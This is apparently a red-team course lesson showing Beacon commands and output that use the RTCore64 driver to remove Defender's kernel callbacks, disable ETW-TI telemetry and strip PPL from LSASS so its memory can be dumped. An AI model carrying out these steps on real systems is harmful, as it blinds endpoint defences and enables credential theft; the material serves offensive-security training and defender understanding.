# Disabling Kernel Protections

This lesson will run through some examples of using RTCore64 and the accompanying BOFs to disable various protections and telemetry that are enforced by the kernel.

## Kernel callbacks

The `list_callbacks` command will show all process, thread, image load, object, and registry callbacks.

```
beacon> list_callbacks
[*] Tasked Beacon to list kernel callbacks

Process Callbacks
-----------------

[0] 0xFFFFF8025F7F22D0 (cng.sys)
[1] 0xFFFFF802611A0030 (WdFilter.sys)
[2] 0xFFFFF8025FAD6E10 (ksecdd.sys)
[3] 0xFFFFF8025FCD0F10 (dxgkrnl.sys)
[4] 0xFFFFF80261981F10 (tcpip.sys)
[5] 0xFFFFF80261F10710 (iorate.sys)
[6] 0xFFFFF80260240F60 (CI.dll)
[7] 0xFFFFF80262284DE0 (UCPD.sys)
[8] 0xFFFFF80262320D00 (peauth.sys)
[9] 0xFFFFF80264FACC10 (KslD.sys)
[10] 0xFFFFF802643C1B80 (wtd.sys)

Thread Callbacks
----------------

[0] 0xFFFFF80261170950 (WdFilter.sys)
[1] 0xFFFFF80261180A10 (WdFilter.sys)
[2] 0xFFFFF80263B63A60 (mmcss.sys)
[3] 0xFFFFF80264FACAD0 (KslD.sys)
[4] 0xFFFFF80264FACB70 (KslD.sys)

ImageLoad Callbacks
-------------------

[0] 0xFFFFF8026116F240 (WdFilter.sys)
[1] 0xFFFFF80262A272E0 (ahcache.sys)
[2] 0xFFFFF80264FACA30 (KslD.sys)

Process Handle Operations
-------------------------

Callback Entry @ 0xFFFFB781B96976F8
  Callback not active

Callback Entry @ 0xFFFFCE8D054FA430
  PreOperation  : 0xFFFFF802622846B0 (0x1) (UCPD.sys)
  PostOperation : None

Thread Handle Operations
------------------------

Callback Entry @ 0xFFFFCE8D054FA470
  PreOperation  : 0xFFFFF802622846B0 (0x1) (UCPD.sys)
  PostOperation : None

Registry Callbacks
------------------

0xFFFFF802CECF72B0 (ntoskrnl.exe)
0xFFFFF8026116B5D0 (WdFilter.sys)
0xFFFFF8026228AFB0 (UCPD.sys)
0xFFFFF802CE654110 (ntoskrnl.exe)
0xFFFFF802636B10C0 (bfs.sys)
```

The `remove_callback` command expects a "type" (process, thread, etc) and a "target".

```
beacon> help remove_callback
Usage: remove_callback [type] [target]

[type] can be:
  0 = Process Callback
  1 = Thread Callback
  2 = ImageLoad Callback
  3 = Process Handle Callback
  4 = Thread Handle Callback
  5 = Registry Callback

[target] is the driver name, e.g. WdFilter.sys
```

For example, to remove process callbacks for Windows Defender's driver, do:

```
beacon> remove_callback 0 WdFilter.sys
[*] Tasked Beacon to remove a kernel callback

Process Callbacks
-----------------

[0] 0xFFFFF8003B0222D0 (cng.sys)
[1] 0xFFFFF8003C9D0030 (WdFilter.sys) [REMOVED]
[2] 0xFFFFF8003B306E10 (ksecdd.sys)
[3] 0xFFFFF8003B500F10 (dxgkrnl.sys)
[4] 0xFFFFF8003D1B1F10 (tcpip.sys)
[5] 0xFFFFF8003D740710 (iorate.sys)
[6] 0xFFFFF8003BA70F60 (CI.dll)
[7] 0xFFFFF8003DA04DE0 (UCPD.sys)
[8] 0xFFFFF8003FA10D00 (peauth.sys)
[9] 0xFFFFF8003FB2CC10 (KslD.sys)
[10] 0xFFFFF8003FAD1B80 (wtd.sys)
```

## ETW-TI

The `etw_enum` command will take the GUID of an ETW provider, locate it in the relevant hash bucket, and return the value of the _IsEnabled_ field.  Similarly, the `etw_disable` command will patch the _IsEnabled_ field with a 0x0 to disable the provider.

```
beacon> etw_enum {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}
[*] Tasked Beacon to enum ETW-TI provider

ProviderEnableInfo.IsEnabled == 1

beacon> etw_disable {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}
[*] Tasked Beacon to disable ETW-TI provider

beacon> etw_enum {F4E1897C-BB5D-5668-F1D8-040F4D8DD344}
[*] Tasked Beacon to enum ETW-TI provider

ProviderEnableInfo.IsEnabled == 0
```

## Protected Processes

The idea of "protected processes" (PP) started in Windows Vista as a way to enforce DRM restrictions.  The premise was to restrict the level of access a none-protected process can obtain to a protected process, which is achieved by limiting the rights on the process handle returned by APIs like OpenProcess.  For example, if you call OpenProcess with the PROCESS_ALL_ACCESS access rights, the kernel would strip out 'sensitive' rights such as PROCESS_VM_OPERATION, PROCESS_VM_READ, PROCESS_TERMINATE, etc, in an effort to prevent you from doing things that they didn't want you to, even if you were a local admin.

Protected Processes Light (PPL) is an extension of this technology, which added a hierarchical structure with digital signatures and code signing requirements.  There are now multiple signing levels where 'higher' signers can access 'lower' signers, but not the other way around.

The following diagram from James Forshaw's blog shows this at a high level.

![image](image removed)

https://googleprojectzero.blogspot.com/2018/10/injecting-code-into-windows-protected.html

The protection level of a process is stored within the `EPROCESS->Protection` field of a process, which is a `_PS_PROTECTION` structure:

```
struct _PS_PROTECTION {
    union {
        UCHAR Level;
        struct {
            UCHAR Type:   3;
            UCHAR Audit:  1;
            UCHAR Signer: 4;
        };
    };
};
```

Windows 11 and up enables PPL protection on LSASS by default.  Attempting to produce a memory dump of LSASS will be denied, even when you're an admin.

![image](image removed)

We can use the `ppenum` BOF to view the PPL protection level of this process, and it will show a signer level of `PsProtectedSignerLsa`.

```
beacon> ppenum 1008
[*] Tasked Beacon to enum protection level

Level  : 0x41
Audit  : 0
Type   : PsProtectedTypeProtectedLight
Signer : PsProtectedSignerLsa
```

The `pppatch` BOF will reach into the kernel and patch the `_PS_PROTECTION` structure for this process to modify the signer level.  Specifying a level of 0, `PsProtectedSignerNone`, will remove the PPL protection entirely.

```
beacon> help pppatch
Usage: pppatch [pid] [level]

[level] can be
  0 = PsProtectedSignerNone
  1 = PsProtectedSignerAntimalware
  2 = PsProtectedSignerLsa

beacon> pppatch 1008 0
[*] Tasked Beacon to patch protection level

beacon> ppenum 1008
[*] Tasked Beacon to enum protection level

Level  : 0x0
Audit  : 0
Type   : PsProtectedTypeNone
Signer : PsProtectedSignerNone
```

Attempting to dump LSASS memory will now succeed.

![image](image removed)

This is just one example, but the same technique can be leveraged in other ways (e.g. removing the protection to kill a PPL process).
